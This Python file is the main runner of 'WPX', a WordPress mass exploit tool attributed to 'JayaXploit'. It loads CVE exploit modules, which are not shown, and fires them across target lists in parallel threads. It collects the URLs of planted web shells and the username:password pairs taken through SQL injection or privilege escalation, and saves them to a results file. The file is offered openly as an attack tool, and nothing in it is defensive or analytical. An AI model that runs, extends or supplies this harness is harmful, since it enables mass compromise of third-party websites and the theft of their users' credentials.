#!/usr/bin/env python3
"""
WPX — WordPress Mass Exploit Runner

Runs every function in function/ against one or more targets.
Output is grouped per CVE on stdout:

    cve-2026-xxxxx
             |---- shell URL
             |---- user:pass (from SQLi / priv-esc)
    cve-2026-yyyyy
             |---- ...

Usage:
    python main.py -u https://target.com
    python main.py -u target.com -v
    python main.py -l targets.txt -t 10
    python main.py -u target.com -f cve_2026_85097
    python main.py -l targets.txt -o results.txt
    python main.py --list-functions

Output:
    stdout  : grouped per-CVE results (pipe-friendly)
    stderr  : banner + progress bar + summary (suppressed with -q)
"""

import argparse
import importlib
import pkgutil
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from typing import Dict, List, Optional


# ─── ansi ───

class C:
    R = "\033[91m"
    G = "\033[92m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    C = "\033[96m"
    D = "\033[90m"
    W = "\033[97m"
    BD = "\033[1m"
    E = "\033[0m"


def _c(color, text):
    return "%s%s%s" % (color, text, C.E)


# ─── banner (placeholder — ganti kalau kamu punya) ───

BANNER = r"""
██╗    ██╗██████╗ ██╗  ██╗
██║    ██║██╔══██╗╚██╗██╔╝
██║ █╗ ██║██████╔╝ ╚███╔╝
██║███╗██║██╔═══╝  ██╔██╗
╚███╔███╔╝██║     ██╔╝ ██╗
 ╚══╝╚══╝ ╚═╝     ╚═╝  ╚═╝
"""


def print_banner(func_count: int, target_count: int):
    for line in BANNER.strip("\n").split("\n"):
        print(_c(C.M, line), file=sys.stderr)
    print(file=sys.stderr)
    print("  %s  %s" % (
        _c(C.M + C.BD, "WPX"),
        _c(C.D, "— WordPress Mass Exploit Runner"),
    ), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.D, "CreatedBy :"),
        _c(C.G + C.BD, "JayaXploit"),
    ), file=sys.stderr)
    print("  %s  %d function(s) × %d target(s)" % (
        _c(C.D, "Load      :"), func_count, target_count,
    ), file=sys.stderr)
    print(_c(C.D, "  " + "─" * 60), file=sys.stderr)
    print(file=sys.stderr)


# ─── progress bar ───

def progress_bar(done: int, total: int, width: int = 20) -> str:
    pct = (done / total * 100.0) if total else 0.0
    filled = int(width * done / total) if total else 0
    if filled > width:
        filled = width
    return "[%s]%d%%" % ("#" * filled + "-" * (width - filled), int(pct))


class Progress:
    def __init__(self, total: int, width: int = 20, quiet: bool = False):
        self.total = total
        self.done = 0
        self.width = width
        self.quiet = quiet
        self.lock = threading.Lock()
        self._last_len = 0

    def tick(self, prefix: str = "", suffix: str = ""):
        with self.lock:
            self.done += 1
            if self.quiet:
                return
            raw = progress_bar(self.done, self.total, self.width)
            pct = (self.done / self.total * 100.0) if self.total else 0.0
            color = ((C.G + C.BD) if pct >= 100 else C.G if pct >= 90
                     else C.Y if pct >= 50 else C.C)
            line = _c(color, raw)
            if prefix:
                line = _c(C.D, prefix) + " " + line
            if suffix:
                line = line + " " + _c(C.M, suffix)
            visible = (len(raw) + (len(prefix) + 1 if prefix else 0)
                       + (len(suffix) + 1 if suffix else 0))
            pad = max(0, self._last_len - visible)
            sys.stderr.write("\r\033[K" + line + (" " * pad))
            sys.stderr.flush()
            self._last_len = visible

    def finish(self, msg: str = ""):
        if self.quiet:
            return
        with self.lock:
            sys.stderr.write("\r\033[K")
            if msg:
                sys.stderr.write(msg + "\n")
            sys.stderr.flush()


# ─── function discovery ───

@dataclass
class FuncInfo:
    name: str
    vuln_id: str
    vuln_name: str
    timeout: int
    module: object


def discover_functions(pkg_name: str = "function") -> List[FuncInfo]:
    out = []
    try:
        pkg = importlib.import_module(pkg_name)
    except ImportError as e:
        print(_c(C.R, "[!] cannot import package '%s': %s" % (pkg_name, e)),
              file=sys.stderr)
        return out
    pkg_path = getattr(pkg, "__path__", None)
    if not pkg_path:
        print(_c(C.R, "[!] '%s' is not a package" % pkg_name), file=sys.stderr)
        return out
    for modinfo in pkgutil.iter_modules(pkg_path):
        if modinfo.name.startswith("_"):
            continue
        full = "%s.%s" % (pkg_name, modinfo.name)
        try:
            mod = importlib.import_module(full)
        except Exception as e:
            print(_c(C.Y, "[!] skip %s: import failed: %s" % (full, e)),
                  file=sys.stderr)
            continue
        if not hasattr(mod, "exploit") or not callable(mod.exploit):
            continue
        out.append(FuncInfo(
            name=modinfo.name,
            vuln_id=getattr(mod, "VULN_ID", modinfo.name),
            vuln_name=getattr(mod, "VULN_NAME", modinfo.name),
            timeout=int(getattr(mod, "DEFAULT_TIMEOUT", 15)),
            module=mod,
        ))
    out.sort(key=lambda f: f.vuln_id)
    return out


# ─── results ───

@dataclass
class FuncResult:
    vuln_id: str
    vuln_name: str
    target: str
    shells: List[str] = field(default_factory=list)
    creds: List[str] = field(default_factory=list)
    error: Optional[str] = None

    def has_output(self) -> bool:
        return bool(self.shells or self.creds)


def run_one_function(func: FuncInfo, target: str, timeout: int) -> dict:
    try:
        return func.module.exploit(target, timeout=timeout) or {}
    except TypeError:
        try:
            return func.module.exploit(target) or {}
        except Exception as e:
            return {"success": False, "rce": False, "target": target,
                    "vuln": func.vuln_id, "output": "", "details": {},
                    "error": "exploit raised: %s" % e}
    except Exception as e:
        return {"success": False, "rce": False, "target": target,
                "vuln": func.vuln_id, "output": "", "details": {},
                "error": "exploit raised: %s" % e}


def extract_outputs(func: FuncInfo, target: str, res: dict) -> FuncResult:
    fr = FuncResult(vuln_id=func.vuln_id, vuln_name=func.vuln_name,
                    target=target)
    details = res.get("details") or {}
    shell = details.get("shell_url")
    if shell:
        fr.shells.append(shell)
    data = details.get("data") or []
    for item in data:
        if not isinstance(item, dict):
            continue
        user = item.get("username") or item.get("user") or item.get("email")
        pw = item.get("password") or item.get("pass")
        if user and pw:
            fr.creds.append("%s:%s" % (user, pw))
        elif user:
            fr.creds.append(str(user))
    if res.get("error"):
        fr.error = res["error"]
    return fr


# ─── process one target ───

def process_target(target: str, funcs: List[FuncInfo],
                   timeout_override: Optional[int],
                   progress: Progress, verbose: bool) -> List[FuncResult]:
    out = []
    for func in funcs:
        to = timeout_override if timeout_override is not None else func.timeout
        res = run_one_function(func, target, to)
        fr = extract_outputs(func, target, res)
        out.append(fr)
        if verbose:
            if fr.has_output():
                if fr.shells:
                    sys.stderr.write("\r\033[K  %s %-22s %s\n"
                                     % (_c(C.G, "[+]"), func.vuln_id,
                                        _c(C.G, fr.shells[0])))
                if fr.creds:
                    sys.stderr.write("\r\033[K  %s %-22s %d credential(s)\n"
                                     % (_c(C.C, "[*]"), func.vuln_id,
                                        len(fr.creds)))
                sys.stderr.flush()
            elif fr.error:
                sys.stderr.write("\r\033[K  %s %-22s %s\n"
                                 % (_c(C.D, "[-]"), func.vuln_id,
                                    _c(C.D, (fr.error or "")[:80])))
                sys.stderr.flush()
        progress.tick(prefix=target, suffix=func.vuln_id)
    return out


# ─── grouped output ───

def print_grouped(all_results: List[FuncResult]):
    """Print results grouped by VULN_ID, only for CVEs with output."""
    by_vuln: Dict[str, List[FuncResult]] = {}
    for fr in all_results:
        if not fr.has_output():
            continue
        by_vuln.setdefault(fr.vuln_id, []).append(fr)

    if not by_vuln:
        return

    for vuln_id in sorted(by_vuln.keys()):
        frs = by_vuln[vuln_id]
        print(vuln_id)
        for fr in frs:
            for s in fr.shells:
                print("         |---- %s" % s)
            for c in fr.creds:
                print("         |---- %s" % c)


# ─── summary ───

def print_summary(all_results: List[FuncResult], elapsed: float,
                  target_count: int, func_count: int,
                  output_file: Optional[str], quiet: bool):
    if quiet:
        return
    total_shells = sum(len(fr.shells) for fr in all_results)
    total_creds = sum(len(fr.creds) for fr in all_results)
    cvss = {}
    for fr in all_results:
        if fr.has_output():
            cvss[fr.vuln_id] = cvss.get(fr.vuln_id, 0) + 1

    print(file=sys.stderr)
    print(_c(C.D, "  " + "─" * 60), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.G + C.BD, "DONE"),
        _c(C.D, "in %.1fs" % elapsed),
    ), file=sys.stderr)
    print("  %s  %d" % (_c(C.D, "targets  :"), target_count), file=sys.stderr)
    print("  %s  %d" % (_c(C.D, "functions:"), func_count), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.D, "shells   :"),
        _c(C.G + C.BD, str(total_shells)),
    ), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.D, "creds    :"),
        _c(C.C + C.BD, str(total_creds)),
    ), file=sys.stderr)
    if cvss:
        print("  %s  %d CVE(s) with output" % (_c(C.D, "hits     :"), len(cvss)),
              file=sys.stderr)
    if output_file:
        print("  %s  %s" % (_c(C.D, "saved    :"), output_file), file=sys.stderr)
    print(_c(C.D, "  " + "─" * 60), file=sys.stderr)


# ─── CLI ───

def parse_args(argv=None):
    p = argparse.ArgumentParser(
        prog="WPX",
        description="WPX — WordPress Mass Exploit Runner (CreatedBy: JayaXploit)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  python main.py -u https://target.com\n"
            "  python main.py -l targets.txt -t 10 -o results.txt\n"
            "  python main.py -u target.com -f cve_2026_85097\n"
            "  python main.py -u target.com -v\n"
            "  python main.py --list-functions\n"
        ),
    )
    src = p.add_mutually_exclusive_group(required=True)
    src.add_argument("-u", "--url", help="single target (host or URL)")
    src.add_argument("-l", "--list", help="file with targets (one per line)")

    p.add_argument("-f", "--function", action="append", default=None,
                   metavar="NAME",
                   help="run only this function (repeatable)")
    p.add_argument("-t", "--threads", type=int, default=5,
                   help="parallel targets (default: 5)")
    p.add_argument("--timeout", type=int, default=None,
                   help="override per-request timeout for all functions")
    p.add_argument("-o", "--output", help="also write shell URLs to this file")
    p.add_argument("-v", "--verbose", action="store_true",
                   help="print per-function status to stderr")
    p.add_argument("-q", "--quiet", action="store_true",
                   help="suppress banner, progress, summary")
    p.add_argument("--list-functions", action="store_true",
                   help="list discovered functions and exit")
    return p.parse_args(argv)


def load_targets(url: Optional[str], list_path: Optional[str]) -> List[str]:
    targets = []
    if url:
        targets.append(url.strip())
    if list_path:
        try:
            with open(list_path, "r", encoding="utf-8", errors="replace") as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        targets.append(line)
        except OSError as e:
            print(_c(C.R, "[!] cannot read %s: %s" % (list_path, e)),
                  file=sys.stderr)
            sys.exit(2)
    seen = set()
    out = []
    for t in targets:
        k = t.rstrip("/").lower()
        if k not in seen:
            seen.add(k)
            out.append(t)
    return out


# ─── main ───

def main(argv=None) -> int:
    args = parse_args(argv)

    funcs = discover_functions("function")
    if not funcs:
        print(_c(C.R, "[!] no exploit functions found in function/"),
              file=sys.stderr)
        return 2

    if args.list_functions:
        print(_c(C.C + C.BD, "Discovered functions:"))
        for f in funcs:
            print("  %-22s  %s" % (_c(C.C, f.vuln_id), f.vuln_name))
        return 0

    if args.function:
        wanted = set(args.function)
        funcs = [f for f in funcs if f.vuln_id in wanted or f.name in wanted]
        if not funcs:
            print(_c(C.R, "[!] no matching functions for %s" % ", ".join(wanted)),
                  file=sys.stderr)
            return 2

    targets = load_targets(args.url, args.list)
    if not targets:
        print(_c(C.R, "[!] no targets"), file=sys.stderr)
        return 2

    if not args.quiet:
        print_banner(len(funcs), len(targets))
        for f in funcs:
            print("  %-22s  %s" % (_c(C.C, f.vuln_id),
                                   _c(C.D, f.vuln_name)), file=sys.stderr)
        print(file=sys.stderr)

    total_tasks = len(funcs) * len(targets)
    progress = Progress(total_tasks, quiet=args.quiet)

    all_results: List[FuncResult] = []
    start = time.time()

    try:
        if len(targets) == 1:
            all_results.extend(process_target(targets[0], funcs,
                                              args.timeout, progress,
                                              args.verbose))
        else:
            with ThreadPoolExecutor(max_workers=args.threads) as ex:
                futures = {
                    ex.submit(process_target, t, funcs, args.timeout,
                              progress, args.verbose): t
                    for t in targets
                }
                for fut in as_completed(futures):
                    try:
                        all_results.extend(fut.result())
                    except Exception as e:
                        t = futures[fut]
                        print(_c(C.R, "[!] %s crashed: %s" % (t, e)),
                              file=sys.stderr)
    except KeyboardInterrupt:
        progress.finish(_c(C.Y, "[!] interrupted"))
        return 130

    elapsed = time.time() - start
    progress.finish()

    # grouped stdout output
    print_grouped(all_results)

    # optional file output
    if args.output:
        try:
            with open(args.output, "w", encoding="utf-8") as f:
                for fr in all_results:
                    if not fr.has_output():
                        continue
                    for s in fr.shells:
                        f.write("%s\n" % s)
                    for c in fr.creds:
                        f.write("%s\n" % c)
        except OSError as e:
            print(_c(C.R, "[!] cannot write %s: %s" % (args.output, e)),
              file=sys.stderr)

    # summary
    print_summary(all_results, elapsed, len(targets), len(funcs),
                  args.output, args.quiet)

    total_shells = sum(len(fr.shells) for fr in all_results)
    total_creds = sum(len(fr.creds) for fr in all_results)
    return 0 if (total_shells or total_creds) else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print(_c(C.Y, "\n[!] interrupted"), file=sys.stderr)
        sys.exit(130)